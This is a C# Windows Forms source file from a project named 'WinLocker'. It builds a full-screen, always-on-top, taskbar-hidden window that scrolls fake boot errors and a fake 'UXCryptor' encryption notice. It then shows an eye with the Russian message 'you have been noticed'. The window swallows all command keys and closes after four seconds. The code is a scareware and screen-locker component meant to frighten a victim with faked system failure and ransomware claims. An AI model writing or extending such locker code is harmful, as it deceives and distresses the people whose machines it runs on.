using System;
using System.Drawing;
using System.Windows.Forms;

namespace WinLocker;

class BootForm : Form
{
    readonly Label _lbl;
    readonly System.Windows.Forms.Timer _t = new() { Interval = 60 };
    int _step;
    readonly string[] _errors =
    {
        "Boot error: 0x03527737",
        "Boot error: 0x0266712",
        "Boot error: 0x02897593",
        "Boot error: 0x01447812",
        "Boot error: 0x0150974",
        "Boot error: 0x03873700",
        "Boot error: 0x0700882",
        "Boot error: 0x03803618",
        "Memory section at address 0x0424* is locked!",
        "Service UXCryptor started."
    };

    public BootForm()
    {
        FormBorderStyle = FormBorderStyle.None;
        WindowState     = FormWindowState.Maximized;
        TopMost         = true;
        BackColor       = Color.Black;
        ShowInTaskbar   = false;
        StartPosition   = FormStartPosition.Manual;
        Bounds          = Screen.PrimaryScreen.Bounds;
        DoubleBuffered  = true;

        _lbl = new Label
        {
            Dock      = DockStyle.Fill,
            ForeColor = Color.FromArgb(180, 20, 20),
            BackColor = Color.Black,
            Font      = new Font("Consolas", 16, FontStyle.Bold),
            TextAlign = ContentAlignment.TopLeft,
            Padding   = new Padding(20),
            Text      = "Booting Windows . . ."
        };
        Controls.Add(_lbl);

        Shown += (_, _) =>
        {
            _t.Tick += (_, _) =>
            {
                _step++;
                if (_step <= _errors.Length)
                    _lbl.Text += "\r\n" + _errors[_step - 1];
                else
                {
                    _t.Stop();
                    _lbl.Text = "";
                    ShowEye();
                }
            };
            _t.Start();

            var tm = new System.Windows.Forms.Timer { Interval = 4000 };
            tm.Tick += (_, _) => { tm.Stop(); Close(); };
            tm.Start();
        };
    }

    void ShowEye()
    {
        var panel = new TableLayoutPanel
        {
            Dock = DockStyle.Fill,
            ColumnCount = 1,
            RowCount = 2,
            BackColor = Color.Black,
        };
        panel.RowStyles.Add(new RowStyle(SizeType.Percent, 50));
        panel.RowStyles.Add(new RowStyle(SizeType.Percent, 50));

        var eye = new Label
        {
            Text      = "◉",
            ForeColor = Color.FromArgb(200, 200, 200),
            Font      = new Font("Consolas", 96, FontStyle.Bold),
            AutoSize  = true,
            Anchor    = AnchorStyles.Bottom,
            TextAlign = ContentAlignment.MiddleCenter
        };
        var txt = new Label
        {
            Text      = "ВАС ЗАМЕТИЛИ",
            ForeColor = Color.FromArgb(220, 220, 220),
            Font      = new Font("Consolas", 28, FontStyle.Regular),
            AutoSize  = true,
            Anchor    = AnchorStyles.Top,
            TextAlign = ContentAlignment.MiddleCenter
        };
        panel.Controls.Add(eye, 0, 0);
        panel.Controls.Add(txt, 0, 1);
        Controls.Clear();
        Controls.Add(panel);
    }

    protected override bool ProcessCmdKey(ref Message msg, Keys keyData) => true;
}
